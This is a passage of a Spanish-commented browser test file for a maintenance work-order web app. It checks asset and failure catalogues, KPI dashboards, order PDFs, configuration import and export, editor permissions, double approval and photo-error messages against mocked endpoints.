      /se exige: firma del técnico que la ejecuta, todas las tareas marcadas como hechas/.test(r.atajo) && r.ot2Estado === 'Aprobada'
      && /Para cerrar la orden falta: la firma del técnico que la ejecuta, marcar todas las tareas \(van 0 de 2\)/.test(r.cierre) && r.ot2EstadoTrasCierre !== 'Cerrada' && r.faltaNada === '',
      { atajo: r.atajo, cierre: r.cierre, estado: r.ot2EstadoTrasCierre, nada: r.faltaNada });
    check('Automatización: sin errores de JS', !errs.length, errs.slice(0, 3));
    await ctx.close();
  }
  {
    // Datos maestros: árbol de activos (sistema, ubicación, "es parte de",
    // criticidad) y catálogo de fallas que se pide al cerrar una correctiva.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.soacha.spreadsheetId);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      document.getElementById('loginOverlay')?.remove();
      window.confirmarAccion = async () => true; window.alert = () => {};
      const avisos = []; window.aviso = m => avisos.push(m);
      googleAccessToken = 'SESS.x'; operacionAutenticada = true; usuarioRol = 'admin'; currentUser = { name: 'Ana Admin', email: 'a', initials: 'AA' }; _aplicarRolUI();
      operacionActual = 'soacha'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.soacha.spreadsheetId;
      const valor = (id, v) => { const el = document.getElementById(id); el.value = v; el.dispatchEvent(new Event('change')); };
      const texto = el => (el ? el.textContent.replace(/\s+/g, ' ').trim() : '');
      const out = {};
      const [eq1, eq2] = _cfgEquiposDeSede('soacha').flatMap(g => g.equipos);
      out.eqs = [eq1, eq2];
      await showPanel('configuracion'); await espera(100);
      cfgMostrarSubTab('activos'); await espera(30);
      cfgEditarActivos(); await espera(20);
      const fila = eq => document.querySelector(`.act-tabla tr[data-equipo="${CSS.escape(eq.toLowerCase())}"]`);
      const cambiar = (el, v) => { el.value = v; el.dispatchEvent(new Event('change')); };
      cambiar(fila(eq1).querySelectorAll('input')[0], 'Aire comprimido');
      cambiar(fila(eq1).querySelectorAll('input')[1], 'Sala de compresores');
      cambiar(fila(eq1).querySelectorAll('select')[1], 'A');
      cambiar(fila(eq1).querySelectorAll('input')[2], 'Atlas Copco');
      cambiar(fila(eq2).querySelectorAll('select')[0], eq1);
      cambiar(fila(eq2).querySelectorAll('select')[1], 'C');
      document.getElementById('cfgBuscarEquipo').value = eq2; _actFiltrar(eq2);
      const filas = [...document.querySelectorAll('.act-tabla tbody tr')];
      out.filtro = { total: filas.length, vistas: filas.filter(tr => !tr.hidden).map(tr => tr.dataset.equipo) };
      await cfgGuardarEdicion(); await espera(50);
      const arbol = _cfgActivos('soacha', 'activos')[0];
      out.ficha = arbol && arbol.Datos.equipos[eq1];
      out.hijo = arbol && arbol.Datos.equipos[eq2];
      const nodo1 = [...document.querySelectorAll('#cfgActivos .act-arbol li')].find(li => li.querySelector(':scope > .act-nodo')?.textContent.startsWith(eq1));
      out.arbol = { texto: texto(document.querySelector('#cfgActivos .act-arbol')), hijoDentro: !!nodo1 && [...nodo1.querySelectorAll('li .act-nodo')].some(x => x.textContent.startsWith(eq2)) };
      out.ciclo = _actValidarActivos({ equipos: { X: { padre: 'Y' }, Y: { padre: 'X' } } }).equipos;
      // Catálogo de fallas.
      cfgEditarFallas(); await espera(20);
      out.modosIniciales = _cfgEdicion.datos.modos.length;
      valor('actModo0', 'Fuga de aire');
      document.getElementById('actExigir').checked = true; document.getElementById('actExigir').dispatchEvent(new Event('change'));
      _actAgregarModo(); await espera(10); valor('actModo4', 'vibración alta');
      await cfgGuardarEdicion(); out.repetido = texto(document.getElementById('cfgEditorMsg'));
      _actQuitarModo(4); await espera(10);
      await cfgGuardarEdicion(); await espera(50);
      out.catalogo = (_cfgActivos('soacha', 'fallas')[0] || {}).Datos;
      // Una correctiva de eq1: criticidad en Pendientes y la falla al cerrar.
      await showPanel('pendientes'); await espera(300);
      const o = { id: 'OT-0777', NumeroOrden: 'OT-0777', Title: 'Fuga en el compresor', Equipo: eq1, TipoMantenimiento: 'Correctivo', Prioridad: 'Alta', Estado: 'Aprobada',
        FechaCreacion: new Date().toISOString(), tareas: [], repuestos: [], insumos: [], servicios: [], UserEmail: 'a' };
      const prev = { ...o, id: 'OT-0778', NumeroOrden: 'OT-0778', TipoMantenimiento: 'Preventivo', Equipo: eq2, Title: 'Lubricación' };
      allOrdenes = [o, prev];
      await guardarOrdenEnSheets(o);
      renderPendientes(); await espera(80);
      out.critPend = texto(document.getElementById('pend-OT-0777'));
      out.critHijo = texto(document.getElementById('pend-OT-0778'));
      abrirModalCompletar('OT-0778'); await espera(300);
      out.preventivaSinFalla = document.getElementById('mFallaCaja').hidden;
      abrirModalCompletar('OT-0777'); await espera(300);
      out.caja = { visible: !document.getElementById('mFallaCaja').hidden, etiqueta: document.getElementById('mFallaEtiqueta').textContent,
        modos: [...document.getElementById('mModoFalla').options].map(x => x.textContent) };
      document.getElementById('mFechaEjecucion').value = new Date().toISOString().slice(0, 10);
      document.getElementById('mEjecutadoPor').value = 'Luis Técnico';
      document.getElementById('mObsCierre').value = 'Se cambió el empaque';
      await guardarCierre(); await espera(80); out.sinModo = texto(document.getElementById('alertEditor'));
      valor('mModoFalla', 'Fuga de aire');
      out.causas = [...document.getElementById('mCausaFalla').options].map(x => x.textContent);
      await guardarCierre(); await espera(80); out.sinCausa = texto(document.getElementById('alertEditor'));
      valor('mCausaFalla', 'Empaque dañado');
      await guardarCierre(); await espera(300);
      out.cerrada = { estado: allOrdenes.find(x => x.id === 'OT-0777').Estado, modo: allOrdenes.find(x => x.id === 'OT-0777').ModoFalla, causa: allOrdenes.find(x => x.id === 'OT-0777').CausaFalla };
      out.hojaOrdenes = SH.ordenes;
      await showPanel('configuracion'); await espera(80); cfgMostrarSubTab('activos'); await espera(30);
      out.resumen = { titulo: texto(document.getElementById('cfgActivos')).includes('Lo que más falla'),
        filas: [...document.querySelectorAll('#cfgActivos table tbody tr')].map(tr => [...tr.cells].map(td => td.textContent.trim()).join(' | ')) };
      return out;
    });
    const ordenes = fake.hoja(id, r.hojaOrdenes), enc = ordenes[0] || [];
    const filaOT = ordenes.find(f => f[enc.indexOf('NumeroOrden')] === 'OT-0777') || [];
    check('Árbol de activos: sistema, ubicación, criticidad, fabricante y "es parte de" se guardan; el árbol anida el componente bajo su equipo; un círculo se corta',
      r.ficha && r.ficha.sistema === 'Aire comprimido' && r.ficha.ubicacion === 'Sala de compresores' && r.ficha.criticidad === 'A' && r.ficha.fabricante === 'Atlas Copco'
      && r.hijo && r.hijo.padre === r.eqs[0] && r.hijo.criticidad === 'C'
      && r.filtro.vistas.length < r.filtro.total && r.filtro.vistas.includes(r.eqs[1].toLowerCase()) && r.filtro.vistas.every(x => x.includes(r.eqs[1].toLowerCase()))
      && /Aire comprimido/.test(r.arbol.texto) && r.arbol.hijoDentro && (r.ciclo.X.padre === '' || r.ciclo.Y.padre === ''),
      { ficha: r.ficha, hijo: r.hijo, filtro: r.filtro, arbol: r.arbol, ciclo: r.ciclo });
    check('Catálogo de fallas: trae modos de ejemplo, no deja dos con el mismo nombre y se guarda obligatorio',
      r.modosIniciales === 4 && /mismo nombre/.test(r.repetido) && r.catalogo && r.catalogo.exigir === true && r.catalogo.modos[0].nombre === 'Fuga de aire' && r.catalogo.modos.length === 4,
      { iniciales: r.modosIniciales, repetido: r.repetido, catalogo: r.catalogo });
    check('Órdenes: la criticidad sale junto al equipo; al cerrar una correctiva se pide el modo y la causa (no en una preventiva) y quedan en la hoja',
      /Crit\. A/.test(r.critPend) && /Crit\. C/.test(r.critHijo) && r.preventivaSinFalla && r.caja.visible && r.caja.etiqueta === 'Modo de falla *' && r.caja.modos.includes('Fuga de aire')
      && /Elige el modo de falla/.test(r.sinModo) && r.causas.includes('Empaque dañado') && /Elige la causa/.test(r.sinCausa)
      && r.cerrada.estado === 'Cerrada' && r.cerrada.modo === 'Fuga de aire' && r.cerrada.causa === 'Empaque dañado'
      && filaOT[enc.indexOf('ModoFalla')] === 'Fuga de aire' && filaOT[enc.indexOf('CausaFalla')] === 'Empaque dañado',
      { pend: r.critPend.slice(0, 120), caja: r.caja, sinModo: r.sinModo, sinCausa: r.sinCausa, cerrada: r.cerrada, fila: [filaOT[enc.indexOf('ModoFalla')], filaOT[enc.indexOf('CausaFalla')]] });
    check('Datos maestros: "Lo que más falla" junta las fallas de las órdenes cerradas por modo, equipo y causa',
      r.resumen.titulo && r.resumen.filas.join() === `Fuga de aire | 1 | ${r.eqs[0]} (1) | Empaque dañado (1)`, r.resumen);
    check('Datos maestros: sin errores de JS', !errs.length, errs.slice(0, 3));
    await ctx.close();
  }
  {
    // Informes y tableros: indicadores con meta y semáforo en el Dashboard,
    // diseño del PDF de la orden (con vista previa: la última orden cerrada)
    // y vistas guardadas.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      document.getElementById('loginOverlay')?.remove();
      window.confirmarAccion = async () => true; window.alert = () => {};
      const avisos = []; window.aviso = m => avisos.push(m);
      window.pedirDatos = async () => ({ nombre: 'Cerradas del mes' });
      let documento = ''; window._mostrarDocumentoEnVisor = h => { documento = h; };
      googleAccessToken = 'SESS.x'; operacionAutenticada = true; usuarioRol = 'admin'; currentUser = { name: 'Ana Admin', email: 'a', initials: 'AA' }; _aplicarRolUI();
      operacionActual = 'soacha'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.soacha.spreadsheetId;
      try { localStorage.removeItem('vistasOrdenes_soacha'); } catch (_) { /* sin almacenamiento */ }
      const valor = (id, v) => { const el = document.getElementById(id); el.value = v; el.dispatchEvent(new Event('change')); };
      const texto = el => (el ? el.textContent.replace(/\s+/g, ' ').trim() : '');
      const out = {};
      const hace = h => new Date(Date.now() - h * 3600e3).toISOString();
      const ordenes = () => [
        { id: 'OT-A', NumeroOrden: 'OT-A', Title: 'Lubricación', Equipo: 'CA1', TipoMantenimiento: 'Preventivo', Prioridad: 'Alta', Estado: 'Cerrada', FechaCreacion: hace(6), FechaCierre: hace(1), CostoReal: 100000,
          ModoFalla: 'Fuga', CausaFalla: 'Empaque', MedidasSeguridad: 'Bloqueo y etiquetado', tareas: [], repuestos: [], insumos: [], servicios: [] },
        { id: 'OT-B', NumeroOrden: 'OT-B', Title: 'Ruido', Equipo: 'CA2', TipoMantenimiento: 'Correctivo', Prioridad: 'Alta', Estado: 'Cerrada', FechaCreacion: hace(120), FechaCierre: hace(24), CostoReal: 50000 },
        { id: 'OT-C', NumeroOrden: 'OT-C', Title: 'Fuga', Equipo: 'CA3', TipoMantenimiento: 'Correctivo', Prioridad: 'Urgente', Estado: 'Pendiente', FechaCreacion: hace(10) },
      ];
      allOrdenes = ordenes();
      await _cfgPublicar('soacha', { Id: _cfgNuevoId(), Tipo: 'sla', Datos: { horas: { Urgente: 4, Alta: 24, Media: 72, Baja: 168 } } }, { accion: 'crear' });
      await showPanel('configuracion'); await espera(100);
      cfgMostrarSubTab('informes'); await espera(30);
      // Indicadores.
      cfgNuevoKpi(); valor('infKpiMeta', ''); await cfgGuardarEdicion(); out.sinMeta = texto(document.getElementById('cfgEditorMsg'));
      valor('infKpiMeta', '90'); await cfgGuardarEdicion(); await espera(40);
      cfgNuevoKpi(); valor('infKpiMedida', 'cerradas'); valor('infKpiMeta', '2'); valor('infKpiNombre', 'Cerradas en el mes'); await cfgGuardarEdicion(); await espera(40);
      cfgNuevoKpi(); valor('infKpiMedida', 'preventivas'); valor('infKpiMeta', '60'); valor('infKpiTolerancia', '20'); await cfgGuardarEdicion(); await espera(40);
      cfgNuevoKpi(); valor('infKpiMedida', 'mttr'); valor('infKpiMeta', '24'); valor('infKpiDias', '7'); await cfgGuardarEdicion(); await espera(40);
      out.sentidoMttr = (_cfgActivos('soacha', 'kpi').find(x => x.Datos.medida === 'mttr') || {}).Datos?.sentido;
      out.tabla = texto(document.getElementById('cfgInformes'));
      await showPanel('dashboard'); await espera(300);
      allOrdenes = ordenes(); _infPintarTablero();
      const tab = document.getElementById('kpiTablero');
      out.tablero = { visible: !tab.hidden, tiles: [...tab.querySelectorAll('.inf-kpi')].map(x => ({ clase: [...x.classList].find(c => /^inf-kpi-(verde|amarillo|rojo|gris)$/.test(c)),
        nombre: texto(x.querySelector('.inf-kpi-nombre')), valor: texto(x.querySelector('.inf-kpi-valor')), meta: texto(x.querySelector('.inf-kpi-meta')) })) };
      // Diseño del PDF.
      await showPanel('configuracion'); await espera(80); cfgMostrarSubTab('informes'); await espera(30);
      cfgEditarPdf();
      valor('infPdf_titulo', 'Orden de Mantenimiento'); valor('infPdf_codigo', 'FO-MT-01'); valor('infPdf_color', '#0F766E'); valor('infPdf_pie', 'Documento controlado');
      const sec = document.querySelector('#cfgInformes fieldset input[value="seguridad"]'); sec.checked = false; sec.dispatchEvent(new Event('change'));
      infVerPdf(); out.previa = documento;
      await cfgGuardarEdicion(); await espera(40);
      const o = ordenes()[0];
      out.pdf = _htmlOrdenPdf(o, '', _infPdfDe());
      out.pdfBase = _htmlOrdenPdf(o, '', null);
      // Vistas guardadas.
      await showPanel('lista'); await espera(300);
      allOrdenes = ordenes(); filtrarOrdenes();
      avisos.length = 0; await guardarVistaOrdenes(); out.sinFiltro = avisos.join(' ');
      valor('filtroEstado', 'Cerrada'); await guardarVistaOrdenes();
      out.vistas = [...document.getElementById('filtroVista').options].map(x => x.textContent);
      valor('filtroEstado', ''); filtrarOrdenes();
      out.todas = document.querySelectorAll('#listaContainer .order-item').length;
      valor('filtroVista', '0');
      out.aplicada = { estado: document.getElementById('filtroEstado').value, filas: document.querySelectorAll('#listaContainer .order-item').length,
        borrar: !document.getElementById('btnBorrarVista').hidden };
      await borrarVistaOrdenes(); out.trasBorrar = document.getElementById('filtroVista').hidden;
      return out;
    });
    const tile = n => r.tablero.tiles.find(t => t.nombre === n) || {};
    check('Indicadores: piden su meta; en el Dashboard salen con su valor y el semáforo (a tiempo 50 % rojo, cerradas 2 verde, preventivas 50 % amarillo, tiempo medio para cerrar)',
      /Escribe la meta/.test(r.sinMeta) && r.tablero.visible && r.tablero.tiles.length === 4
      && tile('Cerradas a tiempo').valor === '50 %' && tile('Cerradas a tiempo').clase === 'inf-kpi-rojo' && /Meta ≥ 90 %/.test(tile('Cerradas a tiempo').meta)
      && tile('Cerradas en el mes').valor === '2' && tile('Cerradas en el mes').clase === 'inf-kpi-verde'
      && tile('Preventivas sobre el total').valor === '50 %' && tile('Preventivas sobre el total').clase === 'inf-kpi-amarillo'
      && r.sentidoMttr === 'menor' && /^\d/.test(tile('Tiempo medio para cerrar').valor) && /Últimos 7 días/.test(tile('Tiempo medio para cerrar').meta)
      && /Cerradas en el mes/.test(r.tabla),
      { sinMeta: r.sinMeta, tablero: r.tablero });
    check('Diseño del PDF: título, código, color, pie y secciones cambian el PDF de la orden (y se ve antes de publicar); sin diseño sale el de siempre',
      /Orden de Mantenimiento — OT-B/.test(r.previa) && /Orden de Mantenimiento — OT-A/.test(r.pdf) && /FO-MT-01/.test(r.pdf) && /#0F766E/.test(r.pdf) && /Documento controlado/.test(r.pdf)
      && !/Medidas de Seguridad/.test(r.pdf) && /Modo de falla/.test(r.pdf) && /Fuga/.test(r.pdf)
      && /Orden de Trabajo — OT-A/.test(r.pdfBase) && /Medidas de Seguridad/.test(r.pdfBase) && /#02457A/.test(r.pdfBase) && !/FO-MT-01/.test(r.pdfBase),
      { previa: (r.previa || '').slice(0, 200), pdf: (r.pdf || '').length });
    check('Vistas guardadas: sin filtros no guarda; guarda los filtros con un nombre, los vuelve a poner con un toque y se borra',
      /Primero pon algún filtro/.test(r.sinFiltro) && r.vistas.join() === 'Vistas guardadas…,Cerradas del mes' && r.todas === 3
      && r.aplicada.estado === 'Cerrada' && r.aplicada.filas === 2 && r.aplicada.borrar && r.trasBorrar,
      { sinFiltro: r.sinFiltro, vistas: r.vistas, todas: r.todas, aplicada: r.aplicada, trasBorrar: r.trasBorrar });
    check('Informes y tableros: sin errores de JS', !errs.length, errs.slice(0, 3));
    await ctx.close();
  }
  {
    // Gobierno: exportar e importar la configuración entre sedes (formato
    // maestro), permisos del editor por módulo y aprobación de cuatro ojos
    // (doble aprobación).
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      document.getElementById('loginOverlay')?.remove();
      window.confirmarAccion = async () => true; window.alert = () => {};
      const avisos = []; window.aviso = m => avisos.push(m);
      let descarga = null; window._govDescargar = (nombre, texto) => { descarga = { nombre, texto }; };
      const como = (rol, nombre, email) => { usuarioRol = rol; currentUser = { name: nombre, email, initials: 'XX' }; _aplicarRolUI(); };
      // Cambiar de sede recarga la página en la app (cambiarOperacion): aquí se limpia lo que se recuerda de las hojas.
      const enSede = async sede => {
        Object.keys(_cacheEncabezadosHoja).forEach(k => { delete _cacheEncabezadosHoja[k]; });
        _hojasExistentesCache = null;
        ['CfgPublicada', 'CfgPropuestas', 'CfgHistorial'].forEach(h => _invalidarCacheHoja(h));
        operacionActual = sede; GOOGLE_CONFIG.spreadsheetId = OPERACIONES[sede].spreadsheetId; await cargarConfiguracion({ forzar: true }); await espera(30);
      };
      googleAccessToken = 'SESS.x'; operacionAutenticada = true; como('admin', 'Ana Admin', 'ana@empresa.com');
      operacionActual = 'soacha'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.soacha.spreadsheetId;
      const valor = (id, v) => { const el = document.getElementById(id); el.value = v; el.dispatchEvent(new Event('change')); };
      const marcar = (sel, si = true) => { const el = document.querySelector(sel); el.checked = si; el.dispatchEvent(new Event('change')); };
      const texto = el => (el ? el.textContent.replace(/\s+/g, ' ').trim() : '');
      const out = {};
      // Soacha: una pestaña con un formato (un equipo que Zipaquirá no tiene) y una plantilla.
      await showPanel('configuracion'); await espera(100);
      cfgNuevaPestana(); valor('cfgPesLabel', 'Compresores'); await cfgGuardarEdicion(); await espera(40);
      const clave = _cfgClavePestana(_cfgActivos('soacha', 'pestana')[0]);
      // La otra sede: una que comparta algún equipo con Soacha y no tenga otro.
      const equiposSoacha = _cfgEquiposDeSede('soacha').flatMap(g => g.equipos);
      const destino = ['zipaquira2', 'peru', 'mexico', 'zipaquira'].find(sd => {
        const suyos = new Set(_cfgEquiposDeSede(sd).flatMap(g => g.equipos));
        return equiposSoacha.some(e => suyos.has(e)) && equiposSoacha.some(e => !suyos.has(e));
      });
      const equiposDestino = new Set(_cfgEquiposDeSede(destino).flatMap(g => g.equipos));
      const comun = equiposSoacha.find(e => equiposDestino.has(e)), propio = equiposSoacha.find(e => !equiposDestino.has(e));
      out.equipos = { destino, comun, propio };
      cfgNuevoFormato(clave); valor('cfgForTitulo', 'Compresor maestro');
      marcar(`#cfgEquipos input[value="${CSS.escape(comun)}"]`); marcar(`#cfgEquipos input[value="${CSS.escape(propio)}"]`);
      cfgAgregarCampo(); const n = _cfgEdicion.datos.campos.length - 1; valor(`cfgC${n}_label`, 'Presión'); valor(`cfgC${n}_unidad`, 'psi');
      await cfgGuardarEdicion(); await espera(40);
      await _cfgPublicar('soacha', { Id: _cfgNuevoId(), Tipo: 'plantilla', Datos: { nombre: 'Revisión semanal', descripcion: 'Revisión semanal', tipo: 'Preventivo', prioridad: 'Media',
        observaciones: '', tareas: ['Revisar fugas'], equipos: [] } }, { accion: 'crear' });
      // Exportar.
      cfgMostrarSubTab('gobierno'); await espera(30);
      cfgExportarConfiguracion();
      const exportado = descarga && JSON.parse(descarga.texto);
      out.export = { nombre: descarga && descarga.nombre, tipos: exportado ? exportado.elementos.map(x => x.Tipo).sort() : [] };
      // Importar en la otra sede.
      await enSede(destino);
      const archivo = new File([descarga.texto], 'config.json', { type: 'application/json' });
      await cfgImportarConfiguracion({ files: [archivo], value: 'x' }); await espera(20);
      out.importacion = { filas: _govImportacion.filas.map(f => ({ tipo: f.el.Tipo, accion: f.accion, marcado: f.marcado, avisos: f.avisos.join(' ') })), tabla: texto(document.getElementById('cfgGobierno')) };
      await cfgAplicarImportacion(); await espera(40);
      const fz = _cfgActivos(destino, 'formato')[0];
      out.importado = { formato: fz && fz.Datos.titulo, equipos: fz ? fz.Datos.equipos : [], pestana: _cfgActivos(destino, 'pestana').length, plantilla: _cfgActivos(destino, 'plantilla').length,
        motivo: (fz || {}).Nota };
      // Otra vez el mismo archivo: ya está igual.
      await cfgImportarConfiguracion({ files: [archivo], value: 'x' }); await espera(10);
      out.reimportar = _govImportacion.filas.map(f => f.accion);
      cfgCancelarImportacionConfig();
      out.noEsConfig = (await (async () => { avisos.length = 0; await cfgImportarConfiguracion({ files: [new File(['{"a":1}'], 'x.json')], value: '' }); return avisos.join(' '); })());
      // Permisos: Eddie solo listas; los demás editores, nada.
      await enSede('soacha');
      cfgMostrarSubTab('gobierno'); await espera(20);
      cfgEditarPermisos();
      document.getElementById('govNuevoCorreo').value = 'Eddie@Empresa.com'; _govAgregarEditor(); await espera(10);
      marcar('#cfgGobierno .gov-tabla input[aria-label="Listas para eddie@empresa.com"]');
      valor('govPorDefecto', 'ninguno');
      await cfgGuardarEdicion(); await espera(40);
      out.permisos = (_cfgActivos('soacha', 'permisos')[0] || {}).Datos;
      como('editor', 'Eddie Editor', 'eddie@empresa.com');
      cfgMostrarSubTab('formatos'); await espera(20);
      out.formatosSoloLectura = texto(document.querySelector('#cfgFormatos .solo-lectura-aviso'));
      out.excelOculto = [...document.querySelectorAll('#cfgFormatos label.cfg-subir')].every(l => l.style.display === 'none');
      cfgNuevaPestana(); valor('cfgPesLabel', 'Torres'); await cfgGuardarEdicion(); out.sinPermiso = texto(document.getElementById('cfgEditorMsg')); cfgCancelarEdicion();
      cfgMostrarSubTab('listas'); await espera(20);
      out.listasLibre = !document.querySelector('#cfgListas .solo-lectura-aviso');
      cfgEditarLista('tiposOrden'); document.getElementById('cfgListaNuevo').value = 'Inspección'; cfgListaAgregar();
      document.getElementById('cfgMotivo').value = 'Hace falta'; await cfgGuardarEdicion(); await espera(40);
      out.propuestaEddie = (_cfgPendientes('soacha').find(x => x.Tipo === 'lista') || {}).Codigo;
      cfgMostrarSubTab('gobierno'); await espera(20);
      out.resumenEditor = texto(document.getElementById('cfgGobierno'));
      out.editorNoPermisos = await _cfgProponer('soacha', { Id: _cfgNuevoId(), Tipo: 'permisos', Datos: {} }, { accion: 'crear' }).then(() => 'propuso', e => e.message);
      como('editor', 'Otra Editora', 'otra@empresa.com');
      cfgMostrarSubTab('listas'); await espera(20);
      out.otraSoloLectura = !!document.querySelector('#cfgListas .solo-lectura-aviso');
      // Cuatro ojos con doble aprobación.
      como('admin', 'Ana Admin', 'ana@empresa.com');
      cfgMostrarSubTab('gobierno'); await espera(20);
      cfgEditarPermisos(); marcar('#govCuatroOjos'); await espera(10); valor('govAprobaciones', '2');
      await cfgGuardarEdicion(); await espera(40);
      out.cuatroOjos = (_cfgActivos('soacha', 'permisos')[0] || {}).Datos;
      cfgMostrarSubTab('plantillas'); await espera(20);
      cfgNuevaPlantilla(); valor('cfgPlaNombre', 'Cambio de filtros'); valor('cfgPlaTarea0', 'Cambiar filtro');
      avisos.length = 0; await cfgGuardarEdicion(); await espera(40);
      out.anaPropone = avisos.join(' ');
      const codigoAna = (_cfgPendientes('soacha').find(x => x.Tipo === 'plantilla') || {}).Codigo;
      avisos.length = 0; await cfgAprobarPropuesta(codigoAna); out.anaAprueba = avisos.join(' ');
      como('admin', 'Beto Admin', 'beto@empresa.com');
      avisos.length = 0; await cfgAprobarPropuesta(codigoAna); await espera(20); out.beto1 = avisos.join(' ');
      avisos.length = 0; await cfgAprobarPropuesta(codigoAna); out.beto2 = avisos.join(' ');
      out.publicadaTrasUna = _cfgActivos('soacha', 'plantilla').some(x => x.Datos.nombre === 'Cambio de filtros');
      cfgMostrarSubTab('aprobar'); await espera(20);
      out.tarjeta = texto(document.getElementById('cfgAprobar'));
      como('admin', 'Carla Admin', 'carla@empresa.com');
      avisos.length = 0; await cfgAprobarPropuesta(codigoAna); await espera(30); out.carla = avisos.join(' ');
      const prop = _cfgDe('soacha').propuestas.find(x => x.Codigo === codigoAna);
      out.final = { estado: prop.EstadoPropuesta, revisado: prop.RevisadoPor, publicada: _cfgActivos('soacha', 'plantilla').some(x => x.Datos.nombre === 'Cambio de filtros') };
      return out;
    });
    check('Exportar: un archivo con lo publicado de la sede (sin los permisos)',
      /^configuracion-soacha-\d{4}-\d{2}-\d{2}\.json$/.test(r.export.nombre) && r.export.tipos.join() === 'formato,pestana,plantilla', r.export);
    check('Importar en otra sede (formato maestro): pestaña, formato y plantilla entran; el equipo que esa sede no tiene se quita; lo igual no se vuelve a importar',
      r.equipos.comun && r.equipos.propio && r.importacion.filas.map(f => f.tipo).join() === 'pestana,plantilla,formato' && r.importacion.filas.every(f => f.accion === 'nuevo' && f.marcado)
      && new RegExp('Se quita ' + r.equipos.propio.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')).test(r.importacion.filas[2].avisos) && /Necesita la pestaña "Compresores"/.test(r.importacion.filas[2].avisos)
      && r.importado.formato === 'Compresor maestro' && r.importado.equipos.join() === r.equipos.comun && r.importado.pestana === 1 && r.importado.plantilla === 1
      && /Importado de O-I SOACHA/.test(r.importado.motivo) && r.reimportar.every(a => a === 'igual') && /no es una configuración exportada/.test(r.noEsConfig),
      { equipos: r.equipos, importacion: r.importacion.filas, importado: r.importado, reimportar: r.reimportar, noEsConfig: r.noEsConfig });
    check('Permisos del editor por módulo: Eddie solo propone en Listas (Formatos en solo lectura y bloqueado), otra editora en nada, y un editor no propone permisos',
      r.permisos && JSON.stringify(r.permisos.editores) === '{"eddie@empresa.com":["listas"]}' && r.permisos.porDefecto === 'ninguno'
      && /no tienes permiso para proponer cambios aquí/.test(r.formatosSoloLectura) && r.excelOculto && /No tienes permiso para proponer cambios en "Formatos de lectura"/.test(r.sinPermiso)
      && r.listasLibre && /^PR-/.test(r.propuestaEddie || '') && /En esta sede puedes proponer cambios en: Listas/.test(r.resumenEditor)
      && /solo los cambia un administrador/.test(r.editorNoPermisos) && r.otraSoloLectura,
      { permisos: r.permisos, ro: r.formatosSoloLectura, sinPermiso: r.sinPermiso, libre: r.listasLibre, prop: r.propuestaEddie, resumen: r.resumenEditor, noPerm: r.editorNoPermisos, otra: r.otraSoloLectura });
    check('Cuatro ojos con doble aprobación: el cambio del admin queda por aprobar; no lo aprueba quien lo hizo ni dos veces el mismo; con dos admins distintos se publica',
      r.cuatroOjos && r.cuatroOjos.cuatroOjos && r.cuatroOjos.aprobaciones === 2 && /Quedó como propuesta/.test(r.anaPropone)
      && /No puedes aprobar tu propio cambio/.test(r.anaAprueba) && /Aprobación 1 de 2/.test(r.beto1) && /Ya la aprobaste/.test(r.beto2) && !r.publicadaTrasUna
      && /Aprobada por Beto Admin · falta 1/.test(r.tarjeta) && /quedó publicada/.test(r.carla)
      && r.final.estado === 'Aprobada' && r.final.revisado === 'Beto Admin y Carla Admin' && r.final.publicada,
      { cuatro: r.cuatroOjos, ana: [r.anaPropone, r.anaAprueba], beto: [r.beto1, r.beto2], tarjeta: r.tarjeta.slice(0, 300), carla: r.carla, final: r.final });
    check('Gobierno: sin errores de JS', !errs.length, errs.slice(0, 3));
    await ctx.close();
  }
  {
    // Una foto que no carga dice por qué (lo que respondieron el proxy y el
    // script de fotos), en vez de un "No se pudo cargar" sin pista: en el
    // celular no hay consola donde mirarlo.
    const { ctx, p, errs } = await nuevaPagina(b, {
      '**/foto?id=**': r => r.fulfill({ status: 404, contentType: 'application/json', body: JSON.stringify({ ok: false, mensaje: 'Drive respondió 404' }) }),
      'https://script.google.com/macros/s/fake-apps/**': r => r.fulfill({ status: 200, contentType: 'application/json',
        body: JSON.stringify({ ok: false, mensaje: 'Esa foto no está en la carpeta de fotos de este script (CARPETA_ID) ni compartida por enlace.' }) }),
    });
    const r = await p.evaluate(async () => {
      googleAccessToken = 'SESS.x'; window._fotosUrlSede = () => 'https://script.google.com/macros/s/fake-apps/exec';
      const img = document.createElement('img'), a = document.createElement('a'); a.href = '#';
      await _cargarFotoEnImg('FOTOQUENOCARGA1', img, a);
      return { alt: img.alt, title: img.title, html: _htmlMotivoFotoFallida('FOTOQUENOCARGA1'), enlace: a.href };
    });
    check('Fotos: la que no carga muestra el motivo del script y del proxy, y al tocarla se abre en Drive',
      /^No se pudo cargar — Script de fotos: Esa foto no está en la carpeta de fotos de este script \(CARPETA_ID\)/.test(r.alt)
      && /Proxy: respondió 404 \(Drive respondió 404\)/.test(r.alt) && r.title === r.alt.replace('No se pudo cargar — ', '') && /CARPETA_ID/.test(r.html)
      && r.enlace === 'https://drive.google.com/file/d/FOTOQUENOCARGA1/view', r);
    check('Fotos (motivo): sin errores de JS', !errs.length, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Auditoría (fase 1): el HTML se revalida (304) en vez de bajarse entero
    // en cada apertura, la pantalla de entrada dice que el PIN es de 6 a 8
    // números y la app no se deja encuadrar por otro sitio (clickjacking).
    const sw = fs.readFileSync(path.join(__dirname, '..', 'sw.js'), 'utf8');
    check('Auditoría: el service worker revalida el HTML (no-cache), no lo baja entero cada vez (reload)',
      /fetch\(event\.request\.url, \{ cache: 'no-cache'/.test(sw) && !/cache: 'reload'/.test(sw));
    const { ctx, p, errs } = await nuevaPagina(b);
    const pin = await p.evaluate(() => document.getElementById('loginPin').placeholder);
    check('Auditoría: el PIN de la entrada dice "6 a 8 números"', pin === '6 a 8 números', pin);
    // En un marco de otro origen (la página en blanco de Playwright no es el
